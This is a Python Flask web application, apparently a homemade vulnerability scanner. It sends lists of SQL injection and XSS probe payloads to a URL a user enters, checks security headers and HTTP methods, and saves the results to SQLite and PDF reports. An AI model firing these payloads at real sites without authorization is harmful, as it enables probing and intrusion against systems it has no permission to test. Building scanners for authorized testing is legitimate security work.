from flask import Flask, render_template, request
import requests
import sqlite3
from datetime import datetime
from fpdf import FPDF
import concurrent.futures
import time

app = Flask(__name__)

# ---------- إعداد قاعدة البيانات ----------
def init_db():
    conn = sqlite3.connect('db.sqlite3')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS scans
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  url TEXT,
                  sql_results TEXT,
                  xss_results TEXT,
                  headers_results TEXT,
                  methods_results TEXT,
                  date TEXT)''')
    conn.commit()
    conn.close()

init_db()

# ---------- Payloads ----------
SQL_PAYLOADS = [
    {"payload": "'", "type": "Error-based", "risk": "Medium"},
    {"payload": '"', "type": "Error-based", "risk": "Medium"},
    {"payload": "' OR '1'='1", "type": "Error-based", "risk": "High"},
    {"payload": '" OR "1"="1', "type": "Error-based", "risk": "High"},
    {"payload": "' OR 1=1--", "type": "Union-based", "risk": "High"},
    {"payload": '" OR 1=1--', "type": "Union-based", "risk": "High"},
    {"payload": "' UNION SELECT NULL,NULL--", "type": "Union-based", "risk": "High"},
    {"payload": "' AND SLEEP(3)--", "type": "Time-based Blind", "risk": "High"},
    {"payload": "' AND IF(1=1, SLEEP(3), 0)--", "type": "Time-based Blind", "risk": "High"}
]

XSS_PAYLOADS = [
    {"payload": "<script>alert('XSS')</script>", "risk": "High"},
    {"payload": "<img src=x onerror=alert(1)>", "risk": "High"},
    {"payload": "<svg/onload=alert('XSS')>", "risk": "High"},
    {"payload": "<body onload=alert('XSS')>", "risk": "High"},
    {"payload": "<input autofocus onfocus=alert('XSS')>", "risk": "Medium"},
    {"payload": "<div onmouseover=alert('XSS')>", "risk": "Medium"}
]

SECURITY_HEADERS = ["X-Frame-Options", "X-XSS-Protection", "Content-Security-Policy"]

HTTP_METHODS = ["GET", "POST", "PUT", "DELETE", "TRACE", "OPTIONS"]

# ---------- دوال الفحص ----------
def check_sql_injection(url, method='GET'):
    results = []
    for item in SQL_PAYLOADS:
        p = item["payload"]
        risk = item["risk"]
        type_ = item["type"]
        try:
            start_time = time.time()
            if method.upper() == 'GET':
                r = requests.get(url, params={'test': p}, timeout=10)
            else:
                r = requests.post(url, data={'test': p}, timeout=10)
            elapsed = time.time() - start_time
            if any(x in r.text.lower() for x in ["sql", "error", "warning", "mysql"]):
                results.append(f"[{type_} | {risk}] Potential SQLi with payload: {p}")
            elif elapsed >= 3:
                results.append(f"[{type_} | {risk}] Potential SQLi (Time-based) with payload: {p} (delay {elapsed:.1f}s)")
        except Exception as e:
            results.append(f"Error testing payload {p}: {e}")
    return results

def check_xss(url, method='GET'):
    results = []
    for item in XSS_PAYLOADS:
        p = item["payload"]
        risk = item["risk"]
        try:
            if method.upper() == 'GET':
                r = requests.get(url, params={'test': p}, timeout=10)
            else:
                r = requests.post(url, data={'test': p}, timeout=10)
            if p in r.text:
                results.append(f"[{risk}] Potential XSS with payload: {p}")
        except Exception as e:
            results.append(f"Error testing payload {p}: {e}")
    return results

def check_headers(url):
    results = []
    try:
        r = requests.get(url, timeout=10)
        for h in SECURITY_HEADERS:
            if h not in r.headers:
                results.append(f"Missing security header: {h} (High)")
            else:
                results.append(f"Header {h} present (Low)")
    except Exception as e:
        results.append(f"Error fetching headers: {e}")
    return results

def check_methods(url):
    results = []
    for m in HTTP_METHODS:
        try:
            r = requests.request(m, url, timeout=10)
            if r.status_code not in [200, 301, 302, 403]:
                results.append(f"Method {m} allowed with status {r.status_code} (Medium)")
        except Exception as e:
            results.append(f"Error testing method {m}: {e}")
    return results

# ---------- توليد تقرير PDF ----------
def generate_pdf(url, sql_results, xss_results, headers_results, methods_results):
    pdf = FPDF()
    pdf.add_page()
    pdf.set_font("Arial", 'B', 16)
    pdf.cell(0, 10, f"Advanced Scan Report for {url}", ln=True)
    pdf.set_font("Arial", '', 12)
    pdf.ln(5)
    
    pdf.cell(0, 10, "SQL Injection Results:", ln=True)
    for r in sql_results:
        pdf.multi_cell(0, 10, r)
    pdf.ln(5)
    
    pdf.cell(0, 10, "XSS Results:", ln=True)
    for r in xss_results:
        pdf.multi_cell(0, 10, r)
    pdf.ln(5)
    
    pdf.cell(0, 10, "Security Headers Results:", ln=True)
    for r in headers_results:
        pdf.multi_cell(0, 10, r)
    pdf.ln(5)
    
    pdf.cell(0, 10, "HTTP Methods Results:", ln=True)
    for r in methods_results:
        pdf.multi_cell(0, 10, r)
        
    filename = f"reports/report_{datetime.now().strftime('%Y%m%d%H%M%S')}.pdf"
    pdf.output(filename)
    return filename

# ---------- حفظ النتائج ----------
def save_scan(url, sql_results, xss_results, headers_results, methods_results):
    conn = sqlite3.connect('db.sqlite3')
    c = conn.cursor()
    c.execute(
        "INSERT INTO scans (url, sql_results, xss_results, headers_results, methods_results, date) VALUES (?, ?, ?, ?, ?, ?)",
        (url, "\n".join(sql_results), "\n".join(xss_results), "\n".join(headers_results),
         "\n".join(methods_results), datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
    )
    conn.commit()
    conn.close()

# ---------- المسار الرئيسي ----------
@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        url = request.form.get("url")
        method = request.form.get("method", "GET")
        
        sql_results, xss_results, headers_results, methods_results = [], [], [], []

        with concurrent.futures.ThreadPoolExecutor() as executor:
            f1 = executor.submit(check_sql_injection, url, method)
            f2 = executor.submit(check_xss, url, method)
            f3 = executor.submit(check_headers, url)
            f4 = executor.submit(check_methods, url)
            sql_results = f1.result()
            xss_results = f2.result()
            headers_results = f3.result()
            methods_results = f4.result()

        save_scan(url, sql_results, xss_results, headers_results, methods_results)
        pdf_file = generate_pdf(url, sql_results, xss_results, headers_results, methods_results)

        return render_template("results.html", url=url, sql_results=sql_results, xss_results=xss_results,
                               headers_results=headers_results, methods_results=methods_results, pdf_file=pdf_file)
    return render_template("index.html")

# ---------- سجل الفحوصات ----------
@app.route("/history")
def history():
    conn = sqlite3.connect('db.sqlite3')
    c = conn.cursor()
    c.execute("SELECT id, url, sql_results, xss_results, headers_results, methods_results, date FROM scans ORDER BY id DESC")
    scans = c.fetchall()
    conn.close()
    return render_template("history.html", scans=scans)

if __name__ == "__main__":
    app.run(debug=True)
